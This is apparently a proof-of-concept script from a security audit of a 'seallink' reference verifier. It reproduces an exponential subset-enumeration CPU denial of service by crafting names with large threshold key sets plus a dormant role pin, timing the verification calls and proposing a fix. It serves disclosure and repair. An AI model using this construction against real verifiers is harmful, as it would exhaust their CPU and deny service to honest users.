"""S1-NEW-01 (related: S1-H11(b), L-11) -- exponential SL-IDEN-003 dormant-pin subset enumeration (CPU DoS).

Class:    I (reference bug; draft.28 regression) with a Class-II spec divergence side effect
Severity: HIGH (remote, unauthenticated-cost CPU exhaustion of any verifier that resolves the
          attacker's name; honest large-quorum role policies also become unverifiable)

Claim
-----
The private `Tier1Verifier` helper `_dormant_pin_collides` (draft.28) enumerates *every* subset (sizes 1..32) of the
*union* of all key sets of a name, hashing each subset for every threshold, whenever the name
carries at least one dormant `{"p": H}` role pin.  Cost is ~2^n * n SHA-256 calls for n keys.
A ThresholdPolicy may legally hold 32 keys (common.schema.json ThresholdPolicy maxItems 32), so a
name whose `link.grant` is `{"p": H(1-of-32)}` plus any second dormant pin (`link.cred: {"p": H'}`)
makes `verify_statement` / `resolve_role_policy` / `resolve_manifest` run for ~days.  Anyone can
register such a name and present a single signed statement (or auth challenge, invocation, ...)
to a target verifier; the verdict is eventually ADMIT, i.e. the configuration is "valid".

Spec anchors
------------
* spec/SPEC-03-identity-and-custody.md:43 -- the subset rule is bounded and per key set:
  "(iv) any proper subset S ⊂ R of each such key set R (all subsets of size 2..|R|-1 when
  |R| <= 8, and all size-2 and size-(|R|-1) subsets for all |R| >= 9, up to ThresholdPolicy max 32)".
* schemas/common.schema.json ThresholdPolicy (pks maxItems 32).

Code anchors
------------
* tools/seallink_verifier.py:4355-4377 `_dormant_pin_collides` ("Never sample just the edge
  sizes": `for size in range(1, min(len(keys), 32) + 1): for subset in itertools.combinations(...)`
  over the union of all key sets).
* Callers: tools/seallink_verifier.py:4431 (name value, bounded by the 520-byte value + <=15-key owner
  multisig: ~1 s per resolve_name at 18 keys), 4968 (`resolve_role_policy`, reached from the default
  `verify_statement` branch at 19250 and from every `verify_issuer_role_at_height`), 5968
  (`resolve_manifest`, reached from auth-challenge/upgrade, owner-command, set-entry, device statements,
  invocations and migration).

Proposed minimal fix
--------------------
Restore the normative bound: enumerate per key set R (not the union), all thresholds of the full
set, all subsets of sizes 2..|R|-1 only when |R| <= 8, and only sizes 2 and |R|-1 when |R| >= 9
(the pre-draft.28 `_check_group`), plus explicit BranchKeySpec sub-clauses.  Alternatively cap the
total work and fail closed deterministically, but never enumerate 2^|union|.
"""
from __future__ import annotations

import copy
import json
import sys
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

ID = "S1-NEW-01"
GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
NAME = "id/s1dos"


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def key(label: str) -> dict:
    sk = sl.deterministic_privkey("poc-s1-new-01:" + label)
    return {"sk": sk, "x": sl.xonly_pubkey(sk), "c": sl.compressed_pubkey(sk)}


def base_chain() -> dict:
    data = json.loads((ROOT / "vectors" / "security-conformance-01-wire-identity-origin.json").read_text("utf-8"))
    for case in data["cases"]:
        if case["id"] == "d28-statement-role-fresh":
            return copy.deepcopy(case["inputs"]["chain"])
    raise SystemExit("base vector missing")


OWNER = key("owner")
OWNER_POL = {"kind": "key", "pk": OWNER["c"]}
REG = {"txid": h32("s1dos-registration"), "vout": 0}
PIN = {"name": NAME, "owner_policy": OWNER_POL, "registration": REG}


def build(n: int, dormant_pin: str | None):
    """A name whose link.grant is {"p": H(1-of-n)} and (optionally) a second, dormant role pin."""
    signers = [key(f"grant-{i}") for i in range(n)]
    pks = sorted(k["x"] for k in signers)
    grant_policy = {"m": 1, "pks": pks}
    link = {"grant": {"p": sl.sha256(sl.jcs_encode(grant_policy)).hex()}}
    if dormant_pin is not None:
        link["cred"] = {"p": dormant_pin}
    manifest = {"network": "main", "owner": NAME, "seq": 1, "type": "seallink-manifest/1"}
    chain = base_chain()
    chain["names"][NAME] = sv.make_name_history(
        NAME, REG, OWNER_POL, {"link": link, "m": {"h": sl.content_addr(manifest), "s": 1}},
        first_height=748000, update_height=749000,
    )
    chain["manifests"][sl.content_addr(manifest)] = manifest
    rm.normalize_chain_fixture(chain)
    now = chain["now"]
    payload = {
        "body_sha256": h32("profile body"), "genesis": GENESIS, "issuer": PIN, "network": "main",
        "not_after": now + 3600, "not_before": now - 60, "seq": 1, "statement_kind": "profile-section",
        "subject": {"section_kind": "org.example/bio", "visibility": "public"}, "type": "seallink-statement/1",
    }
    envelope = sl.sign_envelope(payload, [signers[0]["sk"]], policy_pks=pks, m=1)
    return sv.ChainView(chain), envelope, pks


def timed_verify(n: int, dormant_pin: str | None) -> tuple[str, str | None, float]:
    chain, env, _ = build(n, dormant_pin)
    verifier = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    t0 = time.perf_counter()
    res = verifier.verify_statement(env, chain)
    return res.verdict, res.refusal_code, time.perf_counter() - t0


def main() -> int:
    dormant = h32("an unrelated dormant cred policy hash")
    ok = True
    rows = {}
    for n in (12, 15, 17, 19):
        rows[n] = timed_verify(n, dormant)
        print(f"[defect] n={n:2d} keys + dormant pin: verdict={rows[n][0]} code={rows[n][1]} time={rows[n][2]:.3f}s")
    ctrl = timed_verify(19, None)
    print(f"[control] n=19 keys, no dormant pin:  verdict={ctrl[0]} code={ctrl[1]} time={ctrl[2]:.3f}s")

    # (a) The configuration is valid (honest-looking): every run ADMITs.
    ok &= all(r[0] == "ADMIT" for r in rows.values()) and ctrl[0] == "ADMIT"
    # (b) Exponential growth only when the dormant pin exists.
    growth = rows[19][2] / max(rows[15][2], 1e-6)
    per_key = growth ** 0.25
    print(f"[defect] t(19)/t(15) = {growth:.1f}  (~{per_key:.2f}x per added key)")
    ok &= growth >= 6.0
    ok &= rows[19][2] >= 20 * max(ctrl[2], 1e-3)
    # (c) Extrapolate to the schema maximum (32 keys) and to two revealed 32-key roles.
    est32 = rows[19][2] * per_key ** (32 - 19)
    print(f"[defect] extrapolated verify_statement time at 32 keys (ThresholdPolicy max): ~{est32 / 3600:.1f} h")
    ok &= est32 > 3600
    # (d) Spec bound (SPEC-03:43) for |R| = 32: sizes 2 and 31 only -> C(32,2)+C(32,31) subsets.
    print("[spec] SPEC-03:43 bounded enumeration for |R|=32 would hash only", 496 + 32, "subsets (x thresholds)")

    # (d') Second public entrypoint: resolve_manifest (used by auth-challenge, owner-command, set-entry,
    #      device-statement and invocation flows) when the manifest reveals the large role policy.
    def manifest_case(n: int, with_dormant: bool) -> float:
        pks = sorted(key(f"grant-{i}")["x"] for i in range(n))
        grant_policy = {"m": 1, "pks": pks}
        link = {"grant": {"p": sl.sha256(sl.jcs_encode(grant_policy)).hex()}}
        if with_dormant:
            link["cred"] = {"p": dormant}
        manifest = {"network": "main", "owner": NAME, "seq": 1, "type": "seallink-manifest/1",
                    "role_policies": {"grant": grant_policy}}
        chain = base_chain()
        chain["names"][NAME] = sv.make_name_history(NAME, REG, OWNER_POL, {"link": link, "m": {"h": sl.content_addr(manifest), "s": 1}},
                                                    first_height=748000, update_height=749000)
        chain["manifests"][sl.content_addr(manifest)] = manifest
        rm.normalize_chain_fixture(chain)
        view = sv.ChainView(chain)
        verifier = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
        nrec, nerr = verifier.resolve_name(NAME, view)
        t0 = time.perf_counter()
        _, merr = verifier.resolve_manifest(NAME, nrec, {}, view, None, record_head=False)
        took = time.perf_counter() - t0
        print(f"[{'defect' if with_dormant else 'control'}] resolve_manifest, revealed {n}-key role policy, dormant pin={with_dormant}: "
              f"name_err={nerr} manifest_err={merr} time={took:.3f}s")
        return took if (nerr is None and merr is None) else -1.0
    m_def, m_ctrl = manifest_case(18, True), manifest_case(18, False)
    ok &= m_def > 0 and m_ctrl >= 0 and m_def >= 20 * max(m_ctrl, 1e-3)

    # (e) Divergence side effect: a dormant pin over a 3-key subset of a 9-key set is outside the
    #     SPEC-03:43 bound (|R| >= 9 -> sizes 2 and |R|-1 only) yet the reference refuses it.
    chain9, env9, pks9 = build(9, None)
    sub3 = {"m": 2, "pks": pks9[:3]}
    chain9b, env9b, _ = build(9, sl.sha256(sl.jcs_encode(sub3)).hex())
    v9 = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    r9_ctrl = v9.verify_statement(env9, chain9)
    r9_sub = v9.verify_statement(env9b, chain9b)
    print(f"[control] 9-key grant, no dormant pin: {r9_ctrl.verdict} {r9_ctrl.refusal_code}")
    print(f"[divergence] 9-key grant + dormant pin = H(2-of-3 subset): {r9_sub.verdict} {r9_sub.refusal_code} "
          "(SPEC-03:43 bound does not require checking size-3 subsets of |R|>=9)")
    ok &= r9_ctrl.verdict == "ADMIT" and r9_sub.refusal_code == "NAME_VALUE_INVALID"

    if ok:
        print(f"RESULT: CONFIRMED {ID}")
        return 0
    print(f"RESULT: NOT-REPRODUCED {ID}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
